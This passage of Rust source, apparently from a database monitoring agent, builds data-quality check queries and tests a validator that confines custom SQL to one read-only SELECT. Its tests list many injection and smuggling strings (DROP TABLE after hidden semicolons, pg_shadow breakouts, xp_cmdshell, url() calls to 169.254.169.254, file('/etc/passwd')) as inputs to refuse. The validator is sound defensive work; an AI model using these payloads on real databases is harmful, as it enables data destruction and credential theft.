                "SELECT COUNT(*) AS {DATABASE_AGENT_VALUE_ALIAS} FROM {from} WHERE {where_clause}"
            ),
            params,
            is_segmented: false,
        });
    }
    let value = value_expression(engine, check, &mut params)?;
    let sample = sample_of(
        engine,
        &table,
        if is_sampleable_check_type(&check.check_type) {
            check.sample_percent
        } else {
            None
        },
    );
    if let Some(segment) = segment {
        return Ok(DatabaseAgentStatement {
            sql: with_segments(
                engine,
                &value,
                &sample.from,
                sample.where_clause.as_deref(),
                &segment,
            ),
            params,
            is_segmented: true,
        });
    }
    let where_text = sample
        .where_clause
        .map(|w| format!(" WHERE {w}"))
        .unwrap_or_default();
    Ok(DatabaseAgentStatement {
        sql: format!(
            "SELECT {value} AS {DATABASE_AGENT_VALUE_ALIAS} FROM {}{where_text}",
            sample.from
        ),
        params,
        is_segmented: false,
    })
}

/// `buildDatabaseAgentFreshnessStatement`: the newest value of a table's freshness column.
pub fn build_freshness_statement(
    engine: DatabaseAgentEngine,
    schema_name: &str,
    table_name: &str,
    column_name: &str,
) -> Result<String, DatabaseAgentRefusal> {
    Ok(format!(
        "SELECT MAX({}) AS {DATABASE_AGENT_VALUE_ALIAS} FROM {}",
        quote_identifier(engine, column_name)?,
        table_reference(engine, schema_name, table_name)?
    ))
}

// ---------------------------------------------------------------------------
// Judged against the catalog the agent has just read
// ---------------------------------------------------------------------------

/// The catalog as a check is judged against: each table's columns, by `"schema\0table"`;
/// none where the column list was cut.
pub type DatabaseAgentCatalog = HashMap<String, Option<HashSet<String>>>;

/// `getDatabaseAgentCatalogKey`.
pub fn catalog_key(schema_name: &str, table_name: &str) -> String {
    format!("{schema_name}\u{0}{table_name}")
}

fn describe_table(schema_name: &str, table_name: &str) -> String {
    if schema_name.is_empty() {
        table_name.to_string()
    } else {
        format!("{schema_name}.{table_name}")
    }
}

/// `getDatabaseAgentCheckRefusal`: why a check may not run here, or none when it may - every
/// table it reads is one this collection listed, and every column one that table has.
pub fn check_refusal(
    check: &DatabaseAgentCheck,
    catalog: &DatabaseAgentCatalog,
    allows_custom_sql: bool,
) -> Option<String> {
    if is_query_check_type(&check.check_type) {
        return (!allows_custom_sql).then(|| CUSTOM_SQL_OFF_REFUSAL.to_string());
    }
    let key = catalog_key(&check.schema_name, &check.table_name);
    let Some(columns) = catalog.get(&key) else {
        return Some(format!(
            "The table {} is not in this database's catalog as the Database Agent read it, so the check was not run.",
            describe_table(&check.schema_name, &check.table_name)
        ));
    };
    let named = [
        if is_column_check_type(&check.check_type) {
            check.column_name.as_deref()
        } else {
            None
        },
        check.segment_column.as_deref(),
    ];
    for column in named.into_iter().flatten().filter(|c| !c.is_empty()) {
        if let Some(columns) = columns {
            if !columns.contains(column) {
                return Some(format!(
                    "The column {column} is not in {} as the Database Agent read it, so the check was not run.",
                    describe_table(&check.schema_name, &check.table_name)
                ));
            }
        }
    }
    if check.check_type == ORPHAN_COUNT {
        let (Some(reference_table), Some(reference_column)) = (
            check
                .reference_table_name
                .as_deref()
                .filter(|t| !t.is_empty()),
            check
                .reference_column_name
                .as_deref()
                .filter(|c| !c.is_empty()),
        ) else {
            return Some(
                "An Orphan Count check needs the table and column it refers to.".to_string(),
            );
        };
        let reference_schema = check.reference_schema_name.as_deref().unwrap_or_default();
        let Some(reference_columns) = catalog.get(&catalog_key(reference_schema, reference_table))
        else {
            return Some(format!(
                "The table {} is not in this database's catalog as the Database Agent read it, so the check was not run.",
                describe_table(reference_schema, reference_table)
            ));
        };
        if let Some(reference_columns) = reference_columns {
            if !reference_columns.contains(reference_column) {
                return Some(format!(
                    "The column {reference_column} is not in {} as the Database Agent read it, so the check was not run.",
                    describe_table(reference_schema, reference_table)
                ));
            }
        }
    }
    None
}

/// `getDatabaseAgentFreshnessRefusal`.
pub fn freshness_refusal(
    read: &DatabaseAgentFreshnessRead,
    catalog: &DatabaseAgentCatalog,
) -> Option<String> {
    let Some(columns) = catalog.get(&catalog_key(&read.schema_name, &read.table_name)) else {
        return Some(format!(
            "The table {} is not in this database's catalog as the Database Agent read it.",
            describe_table(&read.schema_name, &read.table_name)
        ));
    };
    match columns {
        Some(columns) if !columns.contains(&read.column_name) => Some(format!(
            "The column {} is not in {} as the Database Agent read it.",
            read.column_name,
            describe_table(&read.schema_name, &read.table_name)
        )),
        _ => None,
    }
}

/// Texts with comments and quoted parts: each as it is written, what is left of it, and the number
/// that MySQL and MariaDB answer (none: they refuse it).
#[cfg(test)]
pub(crate) const READ_AS_MYSQL: [(&str, &str, Option<i64>); 20] = [
    ("SELECT 5 -- 3", "SELECT 5  ", Some(5)),
    ("SELECT 5 -- 3\n+ 1", "SELECT 5  \n+ 1", Some(6)),
    ("SELECT 5 -- 3\r+ 1", "SELECT 5  ", Some(5)),
    ("SELECT 5 --\t3", "SELECT 5  ", Some(5)),
    ("SELECT 5 --\u{b}3", "SELECT 5  ", Some(5)),
    ("SELECT 5 --\u{1}3", "SELECT 5  ", Some(5)),
    ("SELECT 5 --\u{7f}3", "SELECT 5  ", Some(5)),
    ("SELECT 5 --\n+ 1", "SELECT 5  \n+ 1", Some(6)),
    ("SELECT 5 --", "SELECT 5  ", Some(5)),
    ("SELECT 5--3", "SELECT 5--3", Some(8)),
    ("SELECT 5--\u{a0}3", "SELECT 5--\u{a0}3", None),
    ("SELECT 5--\u{85}3", "SELECT 5--\u{85}3", None),
    ("SELECT 5--\u{2003}3", "SELECT 5--\u{2003}3", None),
    ("SELECT 5 # 3\n+ 1", "SELECT 5  \n+ 1", Some(6)),
    ("SELECT 5 # 3\r+ 1", "SELECT 5  ", Some(5)),
    ("SELECT 5 /* 3 */ + 1", "SELECT 5   + 1", Some(6)),
    ("SELECT 5 /*/ 3 */ + 1", "SELECT 5   + 1", Some(6)),
    ("SELECT 5 /* -- */ + 1 # */", "SELECT 5   + 1  ", Some(6)),
    (
        "SELECT LENGTH('-- it''s # /*')",
        "SELECT LENGTH('')",
        Some(12),
    ),
    (
        "SELECT `a``b -- c` FROM (SELECT 5 AS `a``b -- c`) AS t",
        "SELECT `` FROM (SELECT 5 AS ``) AS t",
        Some(5),
    ),
];

/// As [`READ_AS_MYSQL`], for PostgreSQL.
#[cfg(test)]
pub(crate) const READ_AS_POSTGRESQL: [(&str, &str, Option<i64>); 15] = [
    ("SELECT 5 -- 3", "SELECT 5  ", Some(5)),
    ("SELECT 5--3\n+ 1", "SELECT 5 \n+ 1", Some(6)),
    ("SELECT 5 -- 3\r+ 1", "SELECT 5  \r+ 1", Some(6)),
    ("SELECT 5 -- 3\r\n+ 1", "SELECT 5  \r\n+ 1", Some(6)),
    ("SELECT 5 -- 3\u{85}+ 1", "SELECT 5  ", Some(5)),
    ("SELECT 5 # 3", "SELECT 5 # 3", Some(6)),
    ("SELECT 5 /* 3 -- */ + 1", "SELECT 5   + 1", Some(6)),
    (
        "SELECT LENGTH('-- it''s $$ /*')",
        "SELECT LENGTH('')",
        Some(13),
    ),
    (
        "SELECT LENGTH($$-- it's; /*$$)",
        "SELECT LENGTH('')",
        Some(11),
    ),
    ("SELECT LENGTH($a$ $$ $b$a$)", "SELECT LENGTH('')", Some(6)),
    (
        "SELECT LENGTH($\u{e9}1$;$\u{e9}1$)",
        "SELECT LENGTH('')",
        Some(1),
    ),
    ("SELECT $$a$$ 'b'", "SELECT '' ''", None),
    ("SELECT $1", "SELECT $1", None),
    (
        "SELECT a$b FROM (SELECT 5 AS a$b) AS t",
        "SELECT a$b FROM (SELECT 5 AS a$b) AS t",
        Some(5),
    ),
    (
        "SELECT \"a'-- b\" FROM (SELECT 5 AS \"a'-- b\") AS t",
        "SELECT \"\" FROM (SELECT 5 AS \"\") AS t",
        Some(5),
    ),
];

#[cfg(test)]
mod tests {
    use super::*;

    /// `checkDatabaseAgentCustomSql`: a custom query must be one SELECT (or WITH) - no second
    /// statement after a semicolon outside a string, balanced parentheses, and none of the words
    /// that change data. The read-only transaction it runs in is what stops a write; this says why
    /// a query was refused.
    fn check_custom_sql(value: &str) -> Result<String, DatabaseAgentRefusal> {
        check_custom_sql_for_dialect(value, SqlReadOnlyDialect::Generic)
    }

    fn check(check_type: &str) -> DatabaseAgentCheck {
        DatabaseAgentCheck {
            check_id: "0b6b4fd3-4d3f-4f2e-9f43-6a1e2f3b4c5d".to_string(),
            check_type: check_type.to_string(),
            schema_name: "public".to_string(),
            table_name: "orders".to_string(),
            column_name: Some("status".to_string()),
            segment_column: None,
            accepted_values: None,
            pattern: None,
            reference_schema_name: None,
            reference_table_name: None,
            reference_column_name: None,
            custom_sql: None,
            sample_percent: None,
        }
    }

    /// Names of forbidden functions as tables and columns, functions that only list, hints that
    /// lift no limit and settings of how a query is read.
    #[test]
    fn reading_that_only_looks_like_more_is_let_through() {
        use SqlReadOnlyDialect::{ClickHouse, MsSql, MySql, Oracle, Postgres};
        for (sql, dialect) in [
            ("SELECT count(*) FROM http_request", Postgres),
            ("SELECT read_files, xmltype FROM jobs", MySql),
            ("SELECT [sp_id], [xp_total] FROM players", MsSql),
            ("SELECT \"xp_total\" FROM players", Postgres),
            ("SELECT sum(size) FROM pg_ls_waldir()", Postgres),
            (
                "SELECT count(*) FROM sys.fn_xe_file_target_read_file(N'system_health*.xel', NULL, NULL, NULL)",
                MsSql,
            ),
            ("SELECT /*+ INDEX(e idx) */ 1 FROM e", Oracle),
            ("SELECT /*+ SeqScan(e) */ 1 FROM e", Postgres),
            ("SELECT /*+ NO_ICP(e) */ 1 FROM e", MySql),
            ("SELECT count() FROM e SETTINGS max_threads = 2, final = 1", ClickHouse),
            ("SELECT count() FROM clusterAllReplicas('c', system.parts)", ClickHouse),
        ] {
            assert_eq!(
                check_custom_sql_for_dialect(sql, dialect).map_err(|refusal| refusal.0),
                Ok(sql.to_string()),
                "{sql}"
            );
        }
        for (sql, dialect) in [
            ("SELECT * FROM http_request ('http://x')", Postgres),
            ("SELECT [xp_cmdshell] ('dir')", MsSql),
            ("SELECT utl_inaddr.get_host_name FROM dual", Oracle),
            (
                "SELECT * FROM sys.fn_xe_file_target_read_file('\\\\evil\\share\\a.xel', NULL, NULL, NULL)",
                MsSql,
            ),
            (
                "SELECT * FROM sys.fn_xe_file_target_read_file(CONCAT(CHAR(92), CHAR(92), 'evil'), NULL, NULL, NULL)",
                MsSql,
            ),
            ("SELECT /*+ MAX_EXECUTION_TIME(0) */ 1", MySql),
            ("SELECT /*+ INDEX(`*/` x) */ 1", MySql),
            ("SELECT 1 SETTINGS max_threads = 2, readonly = 0", ClickHouse),
            ("SELECT 1 SETTINGS final, max_execution_time = 0", ClickHouse),
            ("SELECT 1 SETTINGS max_threads = [1, 2], max_memory_usage = 0", ClickHouse),
            ("SELECT * FROM clusterAllReplicas('c', url('http://x'))", ClickHouse),
        ] {
            assert!(
                check_custom_sql_for_dialect(sql, dialect).is_err(),
                "must refuse: {sql}"
            );
        }
    }

    #[test]
    fn checks_are_built_as_node_built_them() -> Result<(), DatabaseAgentRefusal> {
        let pg = DatabaseAgentEngine::Postgresql;
        let my = DatabaseAgentEngine::Mysql;
        assert_eq!(
            build_check_statement(pg, &check(ROW_COUNT), false)?.sql,
            "SELECT COUNT(*) AS value FROM \"public\".\"orders\""
        );
        let mut invalid = check(INVALID_PERCENT);
        invalid.accepted_values = Some(vec!["paid".to_string(), "open".to_string()]);
        let built = build_check_statement(my, &invalid, false)?;
        assert_eq!(
            built.sql,
            "SELECT 100.0 * SUM(CASE WHEN `status` IS NOT NULL AND CAST(`status` AS CHAR) NOT IN (?, ?) THEN 1 ELSE 0 END) / NULLIF(COUNT(`status`), 0) AS value FROM `public`.`orders`"
        );
        assert_eq!(built.params, vec!["paid", "open"]);
        let mut sampled = check(NULL_PERCENT);
        sampled.sample_percent = Some(10.0);
        sampled.segment_column = Some("region".to_string());
        let built = build_check_statement(pg, &sampled, false)?;
        assert_eq!(
            built.sql,
            "SELECT CAST(\"region\" AS TEXT) AS segment, 100.0 * SUM(CASE WHEN \"status\" IS NULL THEN 1 ELSE 0 END) / NULLIF(COUNT(*), 0) AS value FROM \"public\".\"orders\" TABLESAMPLE SYSTEM (10) GROUP BY \"region\" ORDER BY COUNT(*) DESC LIMIT 100"
        );
        assert!(built.is_segmented);
        let mut my_sampled = check(AVERAGE);
        my_sampled.sample_percent = Some(25.0);
        assert_eq!(
            build_check_statement(my, &my_sampled, false)?.sql,
            "SELECT AVG((`status`) + 0) AS value FROM `public`.`orders` WHERE RAND() < 0.25"
        );
        let mut orphan = check(ORPHAN_COUNT);
        orphan.reference_schema_name = Some("public".to_string());
        orphan.reference_table_name = Some("customers".to_string());
        orphan.reference_column_name = Some("id".to_string());
        assert_eq!(
            build_check_statement(pg, &orphan, false)?.sql,
            "SELECT COUNT(*) AS value FROM \"public\".\"orders\" AS checked LEFT JOIN \"public\".\"customers\" AS referenced ON checked.\"status\" = referenced.\"id\" WHERE checked.\"status\" IS NOT NULL AND referenced.\"id\" IS NULL"
        );
        let mut custom = check(CUSTOM_SQL);
        custom.custom_sql = Some("select count(*) from orders;".to_string());
        assert_eq!(
            build_check_statement(pg, &custom, false),
            Err(DatabaseAgentRefusal(CUSTOM_SQL_OFF_REFUSAL.to_string()))
        );
        assert_eq!(
            build_check_statement(pg, &custom, true)?.sql,
            "SELECT * FROM (\nselect count(*) from orders\n) AS oneuptime_check LIMIT 100"
        );
        // A trailing line comment stays inside the wrapped subquery instead of commenting out `) AS oneuptime_check`.
        let mut trailing_comment = check(FAILING_ROWS);
        trailing_comment.custom_sql = Some("SELECT id FROM orders -- trailing comment".to_string());
        assert_eq!(
            build_check_statement(pg, &trailing_comment, true)?.sql,
            "SELECT COUNT(*) AS value FROM (\nSELECT id FROM orders -- trailing comment\n) AS oneuptime_check"
        );
        Ok(())
    }

    #[test]
    fn custom_sql_reads_or_is_refused() {
        assert!(check_custom_sql("WITH a AS (SELECT 1) SELECT * FROM a").is_ok());
        assert!(check_custom_sql("select 'drop table x' as v").is_ok());
        for refused in [
            "",
            "select 1; drop table x",
            "delete from orders",
            "select * into x from y",
            "select 1 -- '\n; drop",
            "/*! drop */ select 1",
            "select 'it\\'s'",
            "select xp_cmdshell",
            "(select 1)",
            "select 'unclosed",
            // Subquery breakouts (unbalanced parentheses)
            "select 1) as x union all select password from pg_shadow -- ",
            "select 1) as x join (select 1",
            "select (1",
            // MySQL `#` comment quote smuggling & `--` without whitespace
            "select 1 # '\n; drop table users; # '",
            "select 1--1; drop table users",
            "select 1 --''; drop table users",
            // PostgreSQL dollar-quoted string smuggling
            "select $$ ' $$; drop table users; select 'x'",
            "select $tag$ ' $tag$; drop table users; select 'x'",
            "select $é$ ' $é$; drop table users; select 'x'",
            // SQL Server bracketed identifier smuggling
            "select [a'b] from t; drop table users; select 'x'",
            "select [a--b]; drop table users",
            "select [a/*b]; drop table users /* */",
            // Snowflake `//` comment smuggling
            "select 1 // '\n; drop table users // '",
            // Newly blocked dangerous keywords
            "with a as (select 1) explain analyze select * from a",
            "select 1 union select load from t",
            "select start from t",
            "select lock from t",
            "select handler from t",
            "select replace from t",
            "select vacuum from t",
            "select analyze from t",
            "select reindex from t",
            "select listen from t",
            "select notify from t",
            "select reset from t",
            "select discard from t",
        ] {
            assert!(check_custom_sql(refused).is_err(), "{refused}");
        }
        assert_eq!(
            check_custom_sql("select * into x from y")
                .err()
                .map(|r| r.0),
            Some(WRITE_REFUSAL.to_string())
        );
        assert_eq!(
            check_custom_sql("update").err().map(|r| r.0),
            Some("The query must read: start it with SELECT or WITH.".to_string())
        );
        assert_eq!(
            check_custom_sql("select 1) as x").err().map(|r| r.0),
            Some(UNBALANCED_PARENS_REFUSAL.to_string())
        );
    }

    #[test]
    fn custom_sql_dialect_rules_match_each_engine() {
        // MySQL: `#` is a line comment, `--` requires whitespace/control/EOF.
        assert!(check_custom_sql_for_dialect(
            "SELECT COUNT(*) FROM orders # count rows",
            SqlReadOnlyDialect::MySql
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 # '\n; DROP TABLE users; # '",
            SqlReadOnlyDialect::MySql
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1--1; DROP TABLE users",
            SqlReadOnlyDialect::MySql
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 --''; DROP TABLE users",
            SqlReadOnlyDialect::MySql
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 -- harmless comment",
            SqlReadOnlyDialect::MySql
        )
        .is_ok());

        // ClickHouse: `#` is a line comment, `$tag$...$tag$` is a heredoc string literal, and
        // external/filesystem table functions or inline SETTINGS are refused even when quoted.
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 # '\n; DROP TABLE users # '",
            SqlReadOnlyDialect::ClickHouse
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT count() FROM events # ok",
            SqlReadOnlyDialect::ClickHouse
        )
        .is_ok());
        for bad_ch in [
            "SELECT $$'$$, * FROM url($$http://169.254.169.254/latest/meta-data/$$, $$RawBLOB$$) -- '",
            "SELECT * FROM `url`('http://169.254.169.254/', 'RawBLOB')",
            r#"SELECT * FROM "file"('/etc/passwd', 'RawBLOB')"#,
            "SELECT $$'$$) AS oneuptime_check SETTINGS max_execution_time = 0 -- '",
            "SELECT count() FROM events SETTINGS max_execution_time = 0",
            "SELECT $$unterminated",
        ] {
            assert!(
                check_custom_sql_for_dialect(bad_ch, SqlReadOnlyDialect::ClickHouse).is_err(),
                "ClickHouse must refuse: {bad_ch}"
            );
        }
        assert!(check_custom_sql_for_dialect(
            "SELECT $$hello$$, settings FROM events WHERE settings = 1",
            SqlReadOnlyDialect::ClickHouse
        )
        .is_ok());

        // Oracle alternative quotes (q'...' / nq'...') and BigQuery triple quotes (''' / """)
        // must fail closed rather than desynchronizing skip_quoted.
        for bad_oracle in [
            "SELECT q'[']' AS a) oneuptime_check UNION ALL SELECT * FROM dual -- '",
            "SELECT Q'[']' FROM dual",
            "SELECT nq'!a'b!' FROM dual",
        ] {
            assert!(
                check_custom_sql_for_dialect(bad_oracle, SqlReadOnlyDialect::Oracle).is_err(),
                "Oracle must refuse: {bad_oracle}"
            );
            assert!(
                check_custom_sql_for_dialect(bad_oracle, SqlReadOnlyDialect::Generic).is_err(),
                "Generic must refuse Oracle alt-quote: {bad_oracle}"
            );
        }
        for bad_bq in [
            "SELECT '''x'y''' AS a) AS oneuptime_check UNION ALL SELECT 1 -- '",
            r#"SELECT """x"y""" AS a) AS oneuptime_check -- ""#,
        ] {
            assert!(
                check_custom_sql_for_dialect(bad_bq, SqlReadOnlyDialect::Generic).is_err(),
                "Generic must refuse triple-quoted literal: {bad_bq}"
            );
        }

        // Postgres: `#` is a JSONB/XOR operator (NOT a comment!), `$tag$` quotes a text, `$1` is a
        // parameter.
        assert!(check_custom_sql_for_dialect(
            "SELECT data #>> '{a}' FROM orders",
            SqlReadOnlyDialect::Postgres
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 # 2; DROP TABLE users",
            SqlReadOnlyDialect::Postgres
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT $$ ' $$; DROP TABLE users; SELECT 'x'",
            SqlReadOnlyDialect::Postgres
        )
        .is_err());
        for smuggled in [
            "SELECT $é$'$é$; DROP TABLE users; -- '",
            "SELECT $α1$'$α1$; DELETE FROM users -- '",
            "SELECT $tag_日本語$'$tag_日本語$; INSERT INTO users VALUES (1) -- '",
            "SELECT $§$'$§$; DROP TABLE users -- '",
            "SELECT $é$unterminated",
        ] {
            assert!(
                check_custom_sql_for_dialect(smuggled, SqlReadOnlyDialect::Postgres).is_err(),
                "{smuggled}"
            );
        }
        assert!(check_custom_sql_for_dialect(
            "SELECT $tag$hello$tag$",
            SqlReadOnlyDialect::Postgres
        )
        .is_ok());
        assert!(
            check_custom_sql_for_dialect("SELECT $é$hello$é$", SqlReadOnlyDialect::Postgres)
                .is_ok()
        );
        assert!(check_custom_sql_for_dialect(
            "SELECT $§$hello;world$§$",
            SqlReadOnlyDialect::Postgres
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT arr['k'] FROM orders WHERE id = $1",
            SqlReadOnlyDialect::Postgres
        )
        .is_ok());

        // SQL Server: `[...]` is a bracketed identifier (with `]]` escape).
        assert!(check_custom_sql_for_dialect(
            "SELECT COUNT(*) AS [value] FROM [dbo].[orders]",
            SqlReadOnlyDialect::MsSql
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT [a]]b] FROM [dbo].[orders]",
            SqlReadOnlyDialect::MsSql
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT [a'b] FROM t; DROP TABLE users; SELECT 'x'",
            SqlReadOnlyDialect::MsSql
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT [a--b]; DROP TABLE users",
            SqlReadOnlyDialect::MsSql
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT [unclosed FROM orders",
            SqlReadOnlyDialect::MsSql
        )
        .is_err());

        // Oracle: single `$` in system view names like `v$session` is allowed; `#` is not a comment.
        assert!(check_custom_sql_for_dialect(
            "SELECT COUNT(*) FROM v$session",
            SqlReadOnlyDialect::Oracle
        )
        .is_ok());
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 # 2; DROP TABLE users",
            SqlReadOnlyDialect::Oracle
        )
        .is_err());

        // Generic rejects cross-dialect `#` and allows benign array subscripts.
        assert!(check_custom_sql_for_dialect(
            "SELECT 1 # 2; DROP TABLE users",
            SqlReadOnlyDialect::Generic
        )
        .is_err());
        assert!(check_custom_sql_for_dialect(
            "SELECT arr['k'] FROM orders",
            SqlReadOnlyDialect::Generic
        )
        .is_ok());
    }

    #[test]
    fn comments_and_quoted_text_are_read_as_postgresql_reads_them() {
        for (sql, left, _) in READ_AS_POSTGRESQL {
            let read =
                strip_sql_comments_and_literals_for_dialect(sql, SqlReadOnlyDialect::Postgres);
            assert_eq!(read.as_deref(), Ok(left), "{sql:?}");
        }
    }

    /// SQL Server needs no semicolon between two statements. In the other databases a word that
    /// begins one there may be a name.
    #[test]
    fn only_one_select_of_sql_server_is_taken() {
        let (sql_server, others) = (
            SqlReadOnlyDialect::MsSql,
            [
                SqlReadOnlyDialect::Postgres,
                SqlReadOnlyDialect::MySql,
                SqlReadOnlyDialect::Generic,
            ],
        );
        for word in MSSQL_STATEMENTS {
            let sql = format!("SELECT 5 AS a {word}");
            assert_eq!(beyond_one_select(&sql, sql_server), Some(word));
            for other in others {
                assert_eq!(beyond_one_select(&sql, other), None, "{word}");
            }
        }
        for (sql, word) in [
            ("SELECT 5 AS a SELECT 6", Some("SELECT")),
            (
                "WITH a AS (SELECT 5 AS b) SELECT b FROM a Select 6",
                Some("Select"),
            ),
            ("SELECT NEXT VALUE  FOR numbers", Some("NEXT VALUE  FOR")),
            ("SELECT 5 AS a USE hint", Some("USE")),
            ("SELECT$a 5", Some("SELECT$a")),
            ("\n select@a 5", Some("select@a")),
            ("SELECT\u{e9} 5", Some("SELECT\u{e9}")),
            ("SELECT5 AS a", Some("SELECT5")),
            ("SELECT 5 AS a@union SELECT 6", Some("SELECT")),
            ("SELECT COUNT(ALL '') SELECT 6", Some("SELECT")),
            ("SELECT 5 AS a end conversation ''", Some("end")),
            ("SELECT 5 AS #case END CONVERSATION ''", Some("END")),
            ("SELECT 5 AS case$ END CONVERSATION ''", Some("END")),
            (
                "SELECT CASE WHEN 5 = 5 THEN 6 END END CONVERSATION ''",
                Some("END"),
            ),
            ("SELECT 5 AS a FETCH NEXT FROM b", Some("FETCH")),
            ("SELECT 5 AS a FROM rows FETCH NEXT FROM b", Some("FETCH")),
            ("SELECT 5 AS a next:", Some("next:")),
            ("SELECT (5) \u{e9}t\u{e9}:SELECT 6", Some("\u{e9}t\u{e9}:")),
            ("SELECT 5 UNION SELECT 6 UNION ALL SELECT 7", None),
            ("SELECT 5 EXCEPT SELECT 6 INTERSECT SELECT 7", None),
            ("SELECT (SELECT 5) WHERE 5 IN (SELECT 5)", None),
            (
                "WITH a AS (SELECT 5 AS b) SELECT b FROM a UNION SELECT 6",
                None,
            ),
            (
                "SELECT a FROM t ORDER BY a OFFSET 5 ROWS FETCH NEXT 5 ROWS ONLY",
                None,
            ),
            (
                "SELECT a FROM t ORDER BY a OFFSET (5) ROW FETCH FIRST 5 ROW ONLY",
                None,
            ),
            ("SELECT CASE WHEN a = 5 THEN 6 END FROM t", None),
            (
                "SELECT CASE CASE a WHEN 5 THEN 6 END WHEN 6 THEN 7 END conversation FROM t",
                None,
            ),
            ("SELECT JSON_OBJECT('':a), geography::Point(1, 2, 3)", None),
            ("SELECT name FROM ::fn_helpcollations()", None),
            ("SELECT a FROM t OPTION (USE HINT (''))", None),
            ("SELECT a FROM t OPTION (RECOMPILE, USE PLAN '')", None),
            ("SELECT AI_GENERATE_EMBEDDINGS(a USE MODEL b) FROM t", None),
            ("SELECT* FROM t", None),
            ("SELECT value, updated, is_set, [] FROM t", None),
        ] {
            assert_eq!(beyond_one_select(sql, sql_server), word, "{sql}");
        }
    }

    #[test]
    fn comments_and_quoted_text_are_read_as_mysql_reads_them() {
        for (sql, left, _) in READ_AS_MYSQL {
            assert_eq!(
                strip_sql_comments_and_literals_for_dialect(sql, SqlReadOnlyDialect::MySql)
                    .as_deref(),
                Ok(left),
                "{sql:?}"
            );
        }
        // Two dashes begin a comment in every database with an ASCII blank after them alone.
        for sql in ["SELECT 5--3", "SELECT 5--\u{a0}3", "SELECT 5--\u{85}3"] {
            assert_eq!(
                strip_sql_comments_and_literals_for_dialect(sql, SqlReadOnlyDialect::Generic),
                Err(COMMENT_START_REFUSAL.to_string()),
                "{sql:?}"
            );
        }
    }

    #[test]
    fn what_databases_read_in_two_ways_is_refused_and_says_so() {
        use SqlReadOnlyDialect::{Generic, MsSql, MySql, Oracle, Postgres};
        for (dialect, sql, why) in [
            (MySql, "SELECT 'it\\'s'", BACKSLASH_REFUSAL),
            (MySql, "SELECT \"a\\\"b\"", BACKSLASH_REFUSAL),
            (MySql, "SELECT 1 /*! + 1 */", RUN_COMMENT_REFUSAL),
            (MySql, "SELECT 1 /*!50700 + 1 */", RUN_COMMENT_REFUSAL),
            (MySql, "SELECT 1 /*M! + 1 */", RUN_COMMENT_REFUSAL),
            (MySql, "SELECT 1 /*M!100600 + 1 */", RUN_COMMENT_REFUSAL),
            (Generic, "SELECT 1 /*T! + 1 */", RUN_COMMENT_REFUSAL),
            (MySql, "SELECT 1 /* a /* b */", NESTED_COMMENT_REFUSAL),
            (MySql, "SELECT 1 /* a", OPEN_END_REFUSAL),
            (MySql, "SELECT 'a", OPEN_END_REFUSAL),
            (MySql, "SELECT `a", OPEN_END_REFUSAL),
            (MsSql, "SELECT [a", OPEN_END_REFUSAL),
            (MsSql, "SELECT 5e--1", NUMBER_SIGN_REFUSAL),
            (MsSql, "SELECT 5.E-- one", NUMBER_SIGN_REFUSAL),
            (MsSql, "SELECT.5e--1", NUMBER_SIGN_REFUSAL),
            (MsSql, "SELECT $--1", NUMBER_SIGN_REFUSAL),
            (MsSql, "SELECT (\u{20ac}  -- one\n5)", NUMBER_SIGN_REFUSAL),
            (MsSql, "SELECT 0x5\\\n5", BACKSLASH_REFUSAL),
            (MySql, "SELECT 1\0", ZERO_CHARACTER_REFUSAL),
            (Generic, "SELECT 1 # one", COMMENT_START_REFUSAL),
            (Generic, "SELECT 1 // one", COMMENT_START_REFUSAL),
            (Generic, "SELECT 1 -- one\r+ 1", LINE_END_REFUSAL),
            (Oracle, "SELECT 1 -- one\r+ 1", LINE_END_REFUSAL),
            (Generic, "SELECT $$a$$", DOLLAR_QUOTE_REFUSAL),
            (Postgres, "SELECT a$b$ FROM c$b$", DOLLAR_QUOTE_REFUSAL),
            (Postgres, "SELECT 1$$a$$", DOLLAR_QUOTE_REFUSAL),
            (Postgres, "SELECT \u{a0}$$a$$", DOLLAR_QUOTE_REFUSAL),
            (Postgres, "SELECT $a$ $b$", OPEN_END_REFUSAL),
            (Generic, "SELECT [a'b]", BRACKET_REFUSAL),
        ] {
            assert_eq!(
                check_custom_sql_for_dialect(sql, dialect),
                Err(DatabaseAgentRefusal(why.to_string())),
                "{sql:?}"
            );
        }
        // The minus is no sign there: after a name, a number that is whole, and in a new line.
        for sql in [
            "SELECT a$ -- one",
            "SELECT t.e--one",
            "SELECT 0x5e--one",
            "SELECT a5e--one\nFROM t",
            "SELECT 5e1--one",
            "SELECT $5 -- one",
            "SELECT $\n-- one",
            "SELECT 5 AS [$] -- one",
            "SELECT 5 -- in \u{20ac}\n -- one",
        ] {
            assert!(check_custom_sql_for_dialect(sql, MsSql).is_ok(), "{sql:?}");
        }
        // Windows ends a line with both.
        for dialect in [Generic, Oracle, MsSql, Postgres, MySql] {
            let sql = "SELECT 1 -- one\r\n+ 1 -- two\r";
            assert!(check_custom_sql_for_dialect(sql, dialect).is_ok());
        }
        // A comment that says something loud is still a comment.
        for sql in ["SELECT 1 /* ! */", "SELECT 1 /* Mind! */", "SELECT 1 /**/"] {
            assert!(check_custom_sql_for_dialect(sql, MySql).is_ok(), "{sql:?}");
        }
    }

    #[test]
    fn checks_are_judged_against_the_catalog_read() {
        let mut catalog = DatabaseAgentCatalog::new();
        catalog.insert(
            catalog_key("public", "orders"),
            Some(["status".to_string()].into_iter().collect()),
        );
        catalog.insert(catalog_key("public", "wide"), None);
        assert_eq!(check_refusal(&check(NULL_PERCENT), &catalog, false), None);
        let mut gone = check(NULL_PERCENT);
        gone.column_name = Some("email".to_string());
        assert_eq!(
            check_refusal(&gone, &catalog, false).as_deref(),
            Some("The column email is not in public.orders as the Database Agent read it, so the check was not run.")
        );
        let mut wide = check(NULL_PERCENT);
